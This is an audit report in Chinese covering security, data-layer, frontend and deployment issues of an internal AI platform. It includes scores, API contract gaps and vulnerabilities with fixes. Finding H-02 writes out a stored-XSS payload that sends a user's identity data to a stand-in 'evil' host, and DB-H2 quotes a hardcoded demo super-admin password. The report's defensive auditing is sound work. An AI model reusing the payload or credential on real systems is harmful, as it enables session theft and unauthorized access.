# AI-HUB 平台安全与生产就绪度审计报告

> 审计日期：2026-10-14
> 审计范围：`D:\workspace\AI-HUB-PLATFORM`（后端 `apps/api`、管理侧 `apps/web`、Worker、`packages/server`、`packages/database`、`packages/contracts`、`infra`、`.github`）+ `D:\workspace\AI-HUB-PORTAL`（门户前端）
> 审计方式：静态代码审查 + 配置核对，未起服务、未连数据库、未跑动态扫描、未联网拉 CVE
> 审计分工：6 个并行审计子代理（后端安全 / 数据层 / 管理侧前端 / 门户前端 / 生产就绪 / 联调断点），本报告为其整合

---

## 0. 执行摘要

### 0.1 总体评分

| 维度 | 得分 | 评价 |
|---|---|---|
| 后端安全基线 | 78/100 | CSRF/Replay/SSRF/ClamAV/ed25519/HttpOnly Cookie/RSA 登录信封齐备，但安全头缺失、上传口存在存储型 XSS、metrics 未授权 |
| 数据层工程质量 | 85/100 | outbox `FOR UPDATE SKIP LOCKED`、乐观锁、敏感字段 `*_hash` 存储、迁移幂等；主要缺口在 session token 明文落库与 seed 误执行风险 |
| 管理侧前端 | 80/100 | HttpOnly Cookie + DOMPurify + CSRF 头 + 路由双层守卫到位；问题集中在硬编码 `scanStatus:"passed"`、审计日志 200 条截断、错误 toast 透传 |
| 门户前端 | 75/100 | 无 `dangerouslySetInnerHTML`、`rehype-sanitize` 真启用、开放跳转白名单到位；生产 sourcemap 外泄、nginx 无安全头、picsum/fontshare 外链、设置页全假 |
| 前后端契约一致性 | 82/100 | 路径+方法层 **零硬断点**（237 条后端路由 vs 177 管理侧调用 + 46 门户函数全部命中）；缺口在响应形状、业务动作漏接、前端写死数据 |
| 生产部署就绪度 | **72/100** | Docker secrets、摘要固定镜像、HSTS、pino 脱敏、liveness/readiness 设计成熟；但 compose.production 漏注 3 个必填环境变量会导致 API 启动崩溃，容器以 root 运行且含 devDependencies，无资源限制与日志轮转 |

**结论**：架构与安全基线在同规模内网平台中属于上游水平，但当前状态**不建议直接上生产**——存在 1 个会导致 API 启动崩溃的配置 P0、1 个可被普通创作者利用的存储型 XSS、1 个会让生产上传全部静默失败的配置 bug，以及若干合规/数据可见性缺口。完成本报告第 9 节 P0 清单（约 1-2 个工程师日工作量）后可达生产准入标准。

### 0.2 漏洞统计

| 等级 | 后端 | 数据层 | 管理侧前端 | 门户前端 | 生产/部署 | 合计 |
|---|---|---|---|---|---|---|
| Critical | 0 | 0 | 0 | 0 | 0 | **0** |
| High | 5 | 3 | 0 | 2 | 4（P0） | **14** |
| Medium | 8 | 6 | 4 | 3 | 7 | **28** |
| Low | 4 | 8 | 4 | 1 | 6 | **23** |
| Info（做对了） | 5 | 8 | 5 | 7 | — | 25 |

### 0.3 最需要立刻处理的 10 件事（P0 速览）

1. **compose.production.yaml 漏注 `LOGIN_ENCRYPTION_PRIVATE_KEY_FILE`**——API 启动即抛异常崩溃，无法上线。
2. **附件上传允许 `.html`/`.htm` 且下载端点无 `Content-Disposition`**——普通创作者可上传含脚本的 HTML，审核员/用户访问即触发存储型 XSS。
3. **生产 artifact 签名校验必抛错**——所有上传静默 `accepted:false`，核心发布功能在生产完全不可用。
4. **`/internal/metrics` 类级 `@Public()`**——未授权拉取 Prometheus 指标（活跃 Key 数、outbox 堆积、路由标签）。
5. **生产容器以 root 运行且未剥离 devDependencies**——容器逃逸面大、镜像体积大，worker 生产仍用 tsx 跑 TS。
6. **`user_sessions.session_id` 明文落库**——DB 泄露即可被冒用会话，应改存 `sha256(token)`。
7. **前端硬编码 `scanStatus:"passed"`**——未扫描制品可凭前端提交直接以"已通过扫描"状态进入审核流。
8. **门户生产 `sourcemap: true`**——完整前端源码随包外泄。
9. **审计日志前端写死 `pageSize=200` 本地过滤**——合规证据失真，超 200 条后筛选/导出会漏事件。
10. **限流中间件在 body parser 之前执行**——`ip+account` 账号维度限流失效，登录挑战限流退化为全 IP 共享。

---

## 1. 架构概览

```
┌─────────────────────────────────────────────────────────────┐
│ 浏览器                                                       │
│  ├─ 管理侧 apps/web  (React 19 + antd 6 + TanStack Query)    │
│  └─ 门户 AI-HUB-PORTAL (React 19 + radix-ui + tailwind 4)   │
└──────────────┬───────────────────────────┬──────────────────┘
               │ 同源 HttpOnly Cookie      │ /v1/* Bearer API Key
               │ + x-csrf-token + nonce    │ (LLM Gateway)
               ▼                            ▼
┌─────────────────────────────────────────────────────────────┐
│  apps/api  (NestJS 10, port 3001)                           │
│  packages/server/src/* (13 业务模块 + system/security)      │
│  packages/contracts/src/* (共享 DTO/错误码/权限码)           │
└──────────────┬───────────────────────────┬──────────────────┘
               │                           │
               ▼                           ▼
┌──────────────────────┐         ┌──────────────────────────┐
│ packages/database    │         │ apps/worker               │
│ Kysely + PostgreSQL │◀───────▶│ outbox worker / ClamAV   │
│ 54 个 migration      │         │ / DingTalk outbox handler │
└──────────────────────┘         └──────────────────────────┘
               │
               ▼
┌─────────────────────────────────────────────────────────────┐
│ 基础设施：PostgreSQL 18 (primary+standby, WAL 归档)         │
│           Garage (S3 兼容对象存储) / ClamAV / Prometheus    │
│           Alertmanager / Grafana / Loki / nginx (TLS)       │
└─────────────────────────────────────────────────────────────┘
```

**技术栈关键事实**：
- 后端：NestJS 10.4.22、Kysely 0.28.2、pg 8.16、pino 9.5、prom-client 15.1、class-validator 0.14、zod 4.1、sanitize-html 2.13
- 管理侧：React 19.2、antd 6.5、DOMPurify 3.2、echarts 6、react-router 6.30
- 门户：React 19.2、@tanstack/react-query 5.90、react-markdown 10 + rehype-sanitize 6、radix-ui 1.6、Vite 6.4
- 数据：PostgreSQL 18，54 个 migration（0001–0045、0048–0056，缺号 0046/0047），outbox 模式做跨服务一致性
- 部署：Docker Compose（生产用 digest 固定镜像 + Docker secrets），nginx TLS 1.2/1.3，GitHub Actions 构建并推 GHCR

---

## 2. 接口联调断点表

> 详细报告：`artifacts/contract-gap-report.md`（联调子代理产出）

### 2.1 总体对齐情况

| 维度 | 数量 |
|---|---|
| 后端路由总数 | 237 |
| 管理侧前端调用唯一端点 | 177 |
| 门户前端调用端点 | 46（5 个为契约层预留、无 UI 消费方） |
| **A 类：前端调了但后端没有（404/405）** | **0** |
| **B 类：后端有但前端没接（孤儿接口）** | **17** |
| **C 类：方法/参数/响应形状不一致** | **6** |
| **D 类：权限断点（前端按钮 vs 后端权限码）** | **4** |
| **E 类：假数据对应后端接口不存在（双缺口）** | **16** |

**关键结论**：路径与方法层零硬断点，所有前端调用都能在后端找到匹配路由。风险集中在响应形状、业务动作漏接和前端写死数据。

### 2.2 表 C：方法/参数/响应形状不一致（P0/P1）

| # | 前端调用 | 后端路由 | 不一致点 | 影响 |
|---|---|---|---|---|
| C1 | `apps/web` `POST /internal/analytics/exports`（`analytics.client.ts:33`）期望同步返回 `rows[]` | `analytics.controller.ts:146` 异步任务 + `POST /exports/:id/download` 标记下载 | **异步语义错配** | 看板"导出"按钮实际不可用；导出任务永远"未下载" |
| C2 | `apps/web` `GET /internal/security/audit-logs`（`security.client.ts:61`）写死 `page=1&pageSize=200` 本地过滤 | `security.controller.ts:54` 支持服务端分页 | **分页语义不一致** | 审计日志超 200 条后筛选/导出缺漏（合规风险） |
| C3 | `apps/web` `GET /applications/:id/assets/:assetId/content` 期望 `{blob, fileName}` | `artifact-upload.controller.ts:363` 返回 `StreamableFile`，无 `Content-Disposition` | **响应头缺失** | 浏览器下载文件名为 assetId；与 H-02 上传 XSS 联动 |
| C4 | `apps/web` `GET /security/audit-exports/:jobId/download` 按 JSON 解析 | `security.controller.ts:134` 返回 NDJSON 流 | **响应类型不一致** | 导出下载解析失败 |
| C5 | `apps/web` `POST /internal/applications`（`publishing.client.ts:167`）发 `{name:"",summary:""}` 草稿占位 | `CreateApplicationRequestDto` 若 `@IsNotEmpty()` | **请求体空串** | 发布向导第一步 400，流程走不下去 |
| C6 | 路由清单标注 imports 接口为 multipart CSV | 实际 controller 收 JSON `{rows}` | 文档标注错误（非代码 bug） | 后续同事可能误改前端 |

### 2.3 表 B：后端已实现但前端未接的孤儿接口（17 条，摘核心）

| 后端路由 | controller:行号 | 权限 | 业务用途 | 优先级 |
|---|---|---|---|---|
| `POST /internal/applications/:id/rollback` | application.controller.ts:545 | APPLICATION_PUBLISH | **回滚到上一发布版本**（发布管理核心动作） | P0 |
| `POST /internal/applications/:id/request-withdraw` | application.controller.ts:517 | APPLICATION_UPDATE | 创作者申请撤回（需审批） | P1 |
| `POST /internal/applications/:id/assets/:assetId/scan` | artifact-upload.controller.ts:454 | APPLICATION_REVIEW | 审核台"重新扫描"按钮 | P1 |
| `POST /internal/applications/:id/deliveries/:channel/assets` | artifact-upload.controller.ts:409 | APPLICATION_UPDATE | 资产绑定到交付渠道 | P1 |
| `POST /internal/applications/:id/interactions/reports/:reportId/resolve` | interaction.controller.ts:171 | APPLICATION_REVIEW | 管理员处理举报 | P1 |
| `GET /internal/applications/:id/interactions/comments/:commentId/anonymous-author` | interaction.controller.ts:199 | APPLICATION_REVIEW | 解析匿名评论作者 | P1 |
| `POST /internal/identity/employees/:id/revoke-sessions` | identity.controller.ts:726 | IDENTITY_EMPLOYEE_MANAGE | 强制下线员工全部会话 | P1 |
| `GET /internal/identity/sync/overview` | identity.controller.ts:611 | IDENTITY_SYNC_READ | 同步健康度趋势（前端目前 trend 写死 0） | P1 |
| `GET /internal/identity/organization-overview` | identity.controller.ts:132 | IDENTITY_EMPLOYEE_READ | 组织架构 KPI | P1 |
| `GET /internal/analytics/exports/:id/download` | analytics.controller.ts:179 | ANALYTICS_EXPORT | 异步导出第二步（与 C1 联动） | P0 |
| `GET /internal/catalog/:id/screenshots/:assetId` | catalog.controller.ts:279 | CATALOG_READ | 详情页截图（目前全是 picsum 占位图） | P1 |
| `GET /internal/model-service/admin/calls` | model-service-usage.controller.ts:125 | MODEL_SERVICE_USAGE_READ_ALL | 管理员下钻模型调用明细 | P2 |
| 其余 B8/B12/B13（unified upload 状态、catalog actions、二维码） | — | — | 未来功能预留 | P3 |

### 2.4 表 D：权限断点

| # | 位置 | 问题 | 建议 |
|---|---|---|---|
| D1 | 创作者中心「归档」按钮（application.client.ts:17） | 后端要求 `APPLICATION_MANAGE`（管理员），前端创作者 owner 也渲染按钮，点击必 403 | 按产品意图二选一：前端按权限码隐藏，或后端放宽为 owner 可归档 |
| D2 | 审核台「转交/认领/释放」按钮 | 后端要求 `APPLICATION_REVIEW`，前端路由守卫是否已按权限隐藏需人工复核 | 以普通审核员账号点测 |
| D3 | 平台 Key 管理 admin/keys | 后端要求 `MODEL_SERVICE_KEY_MANAGE_ALL`，前端路由守卫配置待人工复核 | 复核 `apps/web/src/router` 配置 |
| D4 | 门户创作者发布流程 | 门户已把 approve/request-changes/publish 标为"契约层无 UI"，权限隔离正确 | 保持现状 |

---

## 3. 数据库映射与数据层问题表

> 详细报告：`D:\workspace\AI-HUB-PLATFORM\artifacts\database-findings.md`、`database-schema-overview.md`

### 3.1 High

| # | 问题 | 位置 | CWE | 修复建议 |
|---|---|---|---|---|
| DB-H1 | `user_sessions.session_id` 明文作为 Bearer Token 落库 | `migrations/0002:85-99`、`identity.repository.ts:940` | CWE-312 | 新增 `session_token_hash varchar(64)` 存 `sha256(token)`；Cookie 下发长随机 token（≥32 字节），DB 只存哈希；`findSession` 改为按 hash 查询 |
| DB-H2 | `seed-demo-accounts.mts:22-25` 硬编码 `DEMO-SUPER-ADMIN / Demo-SuperAdmin-2026!` | `scripts/seed-demo-accounts.mts` | CWE-798 | seed 脚本启动时检查 `NODE_ENV === production` 直接退出；密码改从 `DEMO_*_PASSWORD` 环境变量读 |
| DB-H3 | `createDatabase` 不强制 SSL，TLS 完全依赖 `DATABASE_URL` 自带 `?sslmode=require` | `packages/database/src/database.ts:93-102` | CWE-319 | 增加 `DATABASE_REQUIRE_SSL`（默认 true），显式传 `ssl:{rejectUnauthorized:true}`；生产 URL 不含 sslmode 且未显式关闭时启动失败 |

### 3.2 Medium

| # | 问题 | 位置 |
|---|---|---|
| DB-M1 | 连接池 `max=10` 硬编码，无生产推荐值 | `database.ts:16-21` |
| DB-M2 | 目录搜索 `ilike '%q%'` 前导通配，trgm GIN 索引在短查询时加速有限 | `catalog.repository.ts:129-152` |
| DB-M3 | `portal.repository.ts` 40+ 处裸 `sql\`...\`` 模板（当前全部参数绑定无注入，但维护风险高） | `portal.repository.ts` |
| DB-M4 | `notification.createForEvent` TOCTOU 窗口，unique violation 直接 500 | `notification.service.ts:29-56` |
| DB-M5 | `outbox_events.last_error varchar(128)` 未来扩展会截断 | `migrations/0001:25` |
| DB-M6 | `application.service.ts` 版本重复检查是 check-then-insert，unique 冲突未翻译成业务错误 | `application.service.ts:462-466` |

### 3.3 已正确实现（记录备查）

- outbox claim 用 `FOR UPDATE SKIP LOCKED` + CAS（status+claimed_by+attempts），多 worker 安全
- demand claim 用 `owner_employee_id IS NULL` + `version=expectedVersion` 双 CAS
- 所有跨表写操作包在 `withTransaction` 里
- `init:production` 只跑 `pnpm migrate`，不跑 seed；api/worker 启动时不自动 seed
- 敏感字段全部 `*_hash` 存储：`employees.password_hash`、`login_challenges.nonce_hash`、`dingtalk_sso_transactions.state_hash/handoff_token_hash`、`request_replay_nonces.nonce_hash`、`llm_api_keys.key_hash`（HMAC-SHA256）
- 点赞/评分/收藏唯一约束齐全（含 partial unique index 解决软删除冲突）
- 54 个 migration 普遍幂等（`if not exists`），up() 无 `DROP TABLE`
- 全仓无 SQL 注入：动态表名/列名走 `sql.table/sql.ref` 白名单，用户输入全部 `${}` 参数绑定
- `statement_timeout=30s` 兜底慢查询

---

## 4. 前端假数据清单

### 4.1 管理侧 apps/web（25 处明细，摘核心）

> 完整清单：`artifacts/admin-hardcoded-data.md`

| 文件:行号 | 用途 | 问题 | 优先级 |
|---|---|---|---|
| `modules/analytics/platformOverview.ts:84-91,137` | 数据看板 alerts/appRanking/conversionRates/departmentHeatmap/demandFunnel/slaPolicies | 6 个区域永远渲染空数组 | P0 |
| `modules/analytics/platformOverview.ts:80` | 8 个 KPI 卡的趋势 | `trend:{direction:"flat",value:0}` 写死 | P1 |
| `pages/organization/.../useSyncRows.ts:46,67,86-102` | 同步管理告警/趋势/duration | alerts 空、4 个 trend 全 0、duration 写死"—" | P0 |
| `pages/security/components/constants.ts:73-84,150-158` | 安全页"活跃会话"/"扫描成功率" | value 写死"—" | P1 |
| `pages/security/components/constants.ts:218` | 审计日志默认时间范围 | 写死 `2025-06-01`（设计图日期） | P3 |
| `modules/security/security.client.ts:61` | 审计日志拉取 | `pageSize=200` 写死本地过滤（即 C2） | P0 |
| `modules/security/security.client.ts:85-86` | 审计行 operatorDepartment/operatorName | 写死"平台安全"/"系统" | P1 |
| `modules/application/application.client.ts:368` | 创建版本 body | **`scanStatus:"passed"` 前端硬编码**（安全问题 M1） | P0 |
| `modules/application/application.client.ts:271` | 撤回应用 reason | 写死"创作者主动撤回"，不弹输入框 | P3 |
| `modules/creator/creatorMeta.ts:15-50` | 成就徽章/发布建议/开发者资源 | 静态运营位，后端无 CMS 接口 | P2 |
| `modules/marketplace/marketplaceGuide.ts:17-93` | 市场使用指南 4 篇文章 | 完整中文写死 | P2 |
| `pages/assistant/AssistantPage.tsx:178` | 推荐卡使用量 | 写死"暂无数据" | P2 |
| `modules/assistant/assistant.client.ts:41-45` | AI 助手示例问题 | 3 条写死中文 | P2 |
| `src/preview/AssistantPreview.tsx`、`AnalyticsPreview.tsx` | 本地视觉验收 | `mockActor = {permissions:["*"]}` 绕过鉴权（不进生产包） | P3 |

### 4.2 门户 AI-HUB-PORTAL（8 处必须修复 + 14 组合法静态配置）

> 完整清单：`artifacts/portal-hardcoded-data.md`

| 文件:行号 | 用途 | 问题 | 优先级 |
|---|---|---|---|
| `pages/home/HomePage.tsx:190,332,407` | 首页 Hero / Bento 大图 / Accordion 图 | 3 处直接引用 `https://picsum.photos/seed/...` 占位图——**内网裂图 + 第三方窥探用户行为** | P0 |
| `pages/home/HomePage.tsx:305` | Bento 四个统计卡 | 用 `/internal/portal/home` 返回的**推荐子集长度**冒充"总共有 N 项技能/N 个部门"总量 | P0 |
| `pages/dashboard/SettingPage.tsx:10-67` | 个人中心"设置"整页 | 三个开关纯 `useState`，点"保存"只 toast，**无任何 API 调用**，刷新即丢；后端 `/internal/portal/settings` 也不存在 | P0 |
| `components/common/ResourceDetailView.tsx:507-513` + `static-data.ts:347` | 详情页"安全报告"tab | `passed` 时硬编码三条"敏感信息/依赖/权限检测通过"文案，与后端真实扫描项无关 | P1 |
| `components/common/ResourceDetailView.tsx:213-221` | 详情页"能力标签"绿盾 | 任何 tag 都显示"已在企业环境完成能力验证"，与真实验证状态无关 | P1 |
| `index.html:9-10` | 生产加载外部字体 `api.fontshare.com` | 供应链投毒 + 隐私风险 | P1 |

**合法静态配置（保留）**：导航结构、标签枚举、排序选项、空状态文案、`fixtures.ts`（dev-only，生产构建恒关闭）、新建发布表单空草稿默认值。

### 4.3 假数据对应的后端接口存在性（表 E，16 条双缺口）

| # | 前端假数据位置 | 期望接口 | 后端是否存在 |
|---|---|---|---|
| E1 | 创作者成就徽章 | `GET /creator/applications/:id/achievements` | **不存在** |
| E2 | 发布建议 | `GET /content/publishing-tips` | **不存在** |
| E3 | 开发者资源 | `GET /content/developer-resources` | **不存在** |
| E4 | 市场指南 | `GET /content/marketplace-guide` | **不存在** |
| E5 | dashboard 6 个 metric（alerts/appRanking 等） | `GET /analytics/dashboards/:key` | **部分存在**（DTO 未返回这些字段） |
| E6 | SLA 政策卡 | `GET /sla/policies` | **不存在** |
| E7 | 同步告警 | `GET /identity/sync/alerts` | **不存在**（overview 即 B4） |
| E8 | 活跃会话 KPI | `GET /security/active-sessions` | **不存在** |
| E9 | 扫描成功率 | `GET /security/scan/stats` | **不存在** |
| E10 | 推荐卡使用量 | `GET /catalog/:id/usage` | **不存在** |
| E11 | 助手示例问题 | `GET /analytics/assistant/example-questions` | **不存在** |
| E12 | 门户设置页 | `GET/PUT /portal/settings` | **不存在** |
| E13 | 首页 Bento totals | `/portal/home` 应带 totals | **部分存在**（DTO 无 totals） |
| E14 | 安全报告分项 | `metadata.securityChecks[]` | **部分存在**（只有一段文字） |
| E15 | 能力验证绿盾 | `metadata.verifiedCapabilities` | **不存在** |
| E16 | 撤回 reason 写死 | `/withdraw` 接受 reason | **接口存在**（产品交互问题） |

---

## 5. 安全漏洞清单（按严重等级）

### 5.1 High

#### H-01 全站缺失 helmet 安全响应头
- **位置**：`apps/api/src/main.ts`（全文 1–235 行）
- **问题**：bootstrap 全程未挂载 `helmet()`，无 CSP/HSTS/X-Frame-Options/X-Content-Type-Options/Referrer-Policy/Permissions-Policy。`production.middleware.ts` 只做 Origin/CSRF/Replay 校验，不写安全头。
- **影响**：存储型 XSS（H-02）无 CSP 第二道防线；页面可被第三方 iframe 嵌入 → clickjacking；浏览器对客户端可控 mimeType 做 MIME sniffing。
- **CWE**：CWE-693、CWE-1021、CWE-319
- **修复**：`main.ts` 的 `app.listen` 前加 `app.use(helmet({ contentSecurityPolicy: { directives: { defaultSrc:["'self'"], scriptSrc:["'self'"], objectSrc:["'none'"], frameAncestors:["'none'"] } }, hsts: true, frameguard:{action:"deny"}, noSniff: true, referrerPolicy:{policy:"no-referrer"} }))`。

#### H-02 附件上传允许 HTML/HTM 且下载端点无 Content-Disposition → 存储型 XSS
- **位置**：
  - `packages/server/src/application/upload-policy.ts:87-88`（attachment 白名单含 `html`/`htm`）
  - `packages/server/src/application/artifact-upload.controller.ts:401-406`（`StreamableFile` 无 disposition、无 nosniff）
  - `packages/server/src/application/artifact-upload.controller.ts:306-337`（createAsset 接受客户端任意 mimeType）
- **攻击场景**：有 `APPLICATION_UPDATE` 权限的创作者上传含 `<script>fetch('/internal/identity/actor').then(...).then(d=>fetch('https://evil/?d='+btoa(...)))</script>` 的 `.html`，再 POST 创建资产记录 `mimeType:"text/html"`。审核员访问 `GET /internal/applications/:id/assets/:assetId/content` 即以内联 HTML 执行脚本，以受害者会话身份读审计日志/撤销会话/创建管理员角色。
- **CWE**：CWE-79（存储型 XSS）、CWE-434（危险类型文件上传）
- **修复**：
  1. `upload-policy.ts` attachment 白名单移除 `html`/`htm`；
  2. `artifact-upload.controller.ts:401` 统一 `{type:"application/octet-stream", disposition:"attachment; filename=..."}`，图片类仅在 magic bytes 通过后回 `image/*`；
  3. createAsset 服务端从 magic bytes 反推 mimeType，忽略 `body.mimeType`；
  4. 加 `X-Content-Type-Options: nosniff`。
  - 对照：`portal-application-asset.controller.ts:55-57` 已正确设置 attachment，可对齐。

#### H-03 `/internal/metrics` 未授权暴露 Prometheus 指标
- **位置**：`packages/server/src/system/observability/metrics.controller.ts:14-36`（类级 `@Public()`）
- **影响**：匿名 GET 即可拉取活跃 API Key 数、配额临界 Key 数、outbox 堆积量、HTTP 请求量按路由/状态码分桶、DB 就绪状态。可推断平台规模、探测 DB 故障时间窗、枚举未文档化路由、观测 outbox 堆积选择消息注入时机。
- **CWE**：CWE-200、CWE-306
- **修复**：移除 `@Public()`，改 `@Authenticated()` + `@RequiresPermissions(PERMISSIONS.SECURITY_READ)`，或在 nginx 层对 `/internal/metrics` 做源 IP 白名单（仅 Prometheus scrape 网段）。

#### H-04 限流中间件在 body parser 之前执行，账号维度限流失效
- **位置**：
  - `apps/api/src/main.ts:175-232`（中间件注册顺序）
  - `packages/server/src/system/security/rate-limit.middleware.ts:102-110`
- **问题**：`configureApiBodyParsers` 在 `createRateLimitMiddleware` 之后调用。限流中间件运行时 `req.body` 为 undefined，`accountBucketKey` 恒返回 `"unknown"`。`/internal/identity/login/challenge` 的 `ip+account` 规则退化为"全 IP 所有账号共享 20 次/分钟"。
- **CWE**：CWE-770
- **修复**：把 `configureApiBodyParsers` 移到所有 `app.use(...)` 之前；或对 challenge 端点改用 query/session 维度取账号标识。

#### H-05 生产环境 artifact 签名校验必抛错，所有上传静默失败
- **位置**：`apps/api/src/main.ts:238-250`
- **问题**：`createArtifactVerification(storage, acceptInDevelopment=false, ...)` 的 `verify()` 在生产永远 `throw new Error("ARTIFACT_SECURITY_UNAVAILABLE")`，`storage.pipeline.ts:222` catch 后返回 `accepted:false, reason:"INVALID_SIGNATURE"`。生产环境**所有 artifact 上传完成都被标记 failed**，且 main.ts 没有注入真实签名器的通道。这是 fail-closed 设计的过度补偿——核心发布功能在生产完全不可用。
- **CWE**：CWE-1188
- **修复**：`RuntimeConfig` 增加 `artifactSigningPublicKey`；配置缺失时显式禁用 artifact 上传路由（返回 503），而不是让所有上传静默失败。

#### DB-H1 `user_sessions.session_id` 明文落库
（见 §3.1）

#### DB-H2 seed 脚本硬编码超管密码
（见 §3.1）

#### DB-H3 DB 连接不强制 SSL
（见 §3.1）

#### FE-P1 门户生产 `sourcemap: true`
- **位置**：`D:\workspace\AI-HUB-PORTAL\vite.config.ts:23`
- **影响**：生产包输出 `.map`，完整前端源码可被任何人通过 DevTools 读取。
- **修复**：改 `build.sourcemap = false` 或 `"hidden"`。

#### FE-P2 门户 nginx 完全缺安全响应头
- **位置**：`D:\workspace\AI-HUB-PORTAL\deploy\nginx.conf:1-26`
- **问题**：无 CSP / X-Frame-Options / X-Content-Type-Options / HSTS / Referrer-Policy / Permissions-Policy。另：该 nginx 配置只有静态文件 location，**没有 `/internal/` → 后端的 proxy_pass**，按此 Dockerfile 部署后前端 API 请求全 404（待确认是否由上层 Ingress 接管）。
- **修复**：对齐主项目 `infra/docker/nginx.production.conf` 的安全头配置；确认 `/internal` 反代由谁接管。

#### PROD-P0 compose.production.yaml 漏注 3 个生产必填环境变量
- **位置**：`compose.production.yaml` 的 `x-production-environment` 锚点
- **问题**：
  1. 漏注 `LOGIN_ENCRYPTION_PRIVATE_KEY_FILE`——runtime-config 在 production 强制要求，缺失即抛异常，**API 容器启动即崩溃**。
  2. 漏注 `LLM_GATEWAY_HMAC_SECRET` / `LLM_GATEWAY_UPSTREAM_BASE_URL` / `WEB_TARGET_ALLOWLIST`——`/v1/*` 网关不可用，SSRF 白名单回退到 `*.example.com` 占位。
- **修复**：在环境锚点补这些变量（或走 `_FILE` secret 注入），并在 `infra/production/active.env.example` 列出。

#### PROD-P0 生产容器以 root 运行且未剥离 devDependencies
- **位置**：`infra/docker/api.Dockerfile`、`worker.Dockerfile`
- **问题**：无 `USER` 指令，Node 进程以 root 跑；`pnpm install --frozen-lockfile` 全量安装（含 SWC/tsx 等 devDeps）；worker 生产用 `tsx` 跑 TS 源码而非 `node dist/main.js`。
- **修复**：production 阶段加 `USER node`（或新建非 root 用户）；`pnpm prune --prod`；worker 改为跑编译产物。

#### PROD-P0 生产 compose 无资源限制与日志轮转
- **位置**：`compose.production.yaml`
- **问题**：无 `mem_limit`/`cpus`/`pids_limit`；无 `logging.options.max-size/max-file`。单容器 OOM 可拖垮主机，容器日志可撑满磁盘。
- **修复**：每服务加 `deploy.resources.limits`（compose v2）或 `mem_limit`/`cpus`；加 `logging:{driver:json-file, options:{max-size:"10m", max-file:"3"}}`。

### 5.2 Medium（汇总，详见各专项报告）

| # | 问题 | 位置 |
|---|---|---|
| M-01 | CSRF/Replay 防护仅 `NODE_ENV==="production"` 启用，staging/demo 裸奔 | `main.ts:215-223`、`production.middleware.ts:87-90` |
| M-02 | 账号锁定 DoS：5 次/分钟失败即可锁定任意账号（知道工号即可） | `identity.service.ts:76-78,1486-1493` |
| M-03 | 密码策略过弱（仅 8 位 ASCII，无复杂度要求、无 breached 密码检查） | `password.service.ts:40-48` |
| M-04 | 会话 14 天有效期，无空闲超时、无滑动续期 | `identity.service.ts:73` |
| M-05 | SSRF 策略 DNS Rebinding TOCTOU（校验时解析一次，fetch 时再解析） | `ssrf-policy.ts:82-94` |
| M-06 | 限流/登录挑战存储为进程内 Map，多实例部署失效 | `rate-limit.middleware.ts:37-96`、`login-challenge.store.ts:24-59` |
| M-07 | Swagger UI 生产可被 `ENABLE_API_DOCS=true` 开启且无认证 | `apps/api/src/swagger.ts:15-20,49-73` |
| M-08 | DingTalk SSO 3 个 cookie 硬编码 `Secure`，与 session-cookie 策略不一致（dev http 下种不下） | `dingtalk-sso.service.ts:81-82`、`identity.controller.ts:905,940` |
| FE-M1 | 管理侧前端硬编码 `scanStatus:"passed"`，可能绕过服务端扫描 | `apps/web/src/modules/application/application.client.ts:368` |
| FE-M2 | 已废弃明文密码登录函数 `loginWithPassword` 仍导出 | `apps/web/src/modules/auth/auth.client.ts:42-50` |
| FE-M3 | 全局错误 toast 直接拼接后端 `body.message/detail`，后端漏堆栈/SQL 即原样展示 | `apps/web/src/shared/ui/message.tsx:4-12` |
| FE-M4 | 审计日志 `pageSize=200` 前端本地过滤（即 C2） | `apps/web/src/modules/security/security.client.ts:61` |
| FE-P3 | 门户生产页面外联 `picsum.photos`（3 处）+ `api.fontshare.com` 字体 | `HomePage.tsx:190/332/407`、`index.html:9-10` |
| PROD-M1 | Garage `replication_factor=1` 单节点无冗余 | `infra/garage/production-primary.toml` |
| PROD-M2 | WAL 归档仅本地 `cp`，无 off-host（无 wal-g/pgBackRest/S3） | `infra/postgres/primary.conf` |
| PROD-M3 | CI 缺 `pnpm audit`/`dependency-review-action`/`gitleaks` | `.github/workflows/verify.yml` |
| PROD-M4 | Portal 仓库无 CI 且 `.npmrc` 含 `audit=false` | `D:\workspace\AI-HUB-PORTAL\` |
| PROD-M5 | 生产 garage/clamav 无 healthcheck | `compose.production.yaml` |
| PROD-M6 | 基础设施容器（postgres/garage/clamav/prometheus/grafana/loki）未做 read_only/cap_drop 加固 | `compose.production.yaml` |
| PROD-M7 | 无 OpenTelemetry 分布式追踪 | — |

### 5.3 Low（汇总）

- L-01 logout 清除 cookie 时未带 `Secure` 属性（`identity.controller.ts:986-992`）
- L-02 登录挑战 nonce 绑定检查为自比较空操作（`login-encryption.service.ts:111-117`）
- L-03 会话 cookie 无 `__Host-` 前缀、未限定 Path 到 `/internal`（`session-cookie.ts:15-17`）
- L-04 资产上传无独立 IP 维度限流（`main.ts:179-210`）
- L-05 管理侧 `ErrorBoundary` 把 `error.message` 直出给用户（`shared/ui/ErrorBoundary.tsx:82-86`）
- L-06 管理侧 `console.error` 初始化草稿失败时打错误对象（`ApplicationCreateWizardPage.tsx:132`）
- L-07 管理侧 `preview/` 目录 mock actor `permissions:["*"]`（不进生产包，但需在 build input 显式排除）
- L-08 连接池 `max=10` 硬编码、catalog 搜索前导通配、portal.repository 裸 SQL 维护风险、notification/application-service unique violation 未翻译成业务错误
- L-09 单网络无分段（所有服务在同一 `application` 网络）
- L-10 Alertmanager webhook URL 硬编码在仓库配置

### 5.4 已做对的安全机制（Info，记录备查）

- pino 日志 redact 覆盖 Authorization/Cookie/Password/Secret，connection string 与 Bearer token 正则脱敏
- ProblemDetailsFilter 不泄露堆栈，未捕获异常统一返回 `INTERNAL_ERROR`
- API Key 用 HMAC-SHA256 索引查找，主路径非常量时间比对（O(1) 查库），双密钥过渡正确
- DingTalk SSO state cookie + DB hash 双重校验、browserBinding 防 CSRF、transaction 一次性消费、handoff token 2 分钟短 TTL
- 上传管线 ClamAV 失败关闭（fail-closed）
- 管理侧富文本走 DOMPurify 白名单 + afterSanitizeAttributes 强制 `rel="noopener noreferrer nofollow"` + 拒 `data:`/协议相对 URL
- 门户无 `dangerouslySetInnerHTML`，`rehype-sanitize` 真启用且未放宽 schema
- 门户开放跳转白名单校验（必须 `/` 开头、拒 `//`、拒 `@`、拒非 http(s) 协议）
- 写操作统一带 `credentials:"same-origin"` + `x-csrf-token` + `x-request-nonce` + `x-request-timestamp`
- 无 `eval`/`new Function`/`document.write`；无 child_process/execSync；无命令注入面
- 路径穿越：`assertApplicationStorageKey` 拦截 `..` 与 `\`；objectKey 由服务端生成
- outbox claim 用 `clock_timestamp()` 修正时钟偏差（曾出过事故，已修）
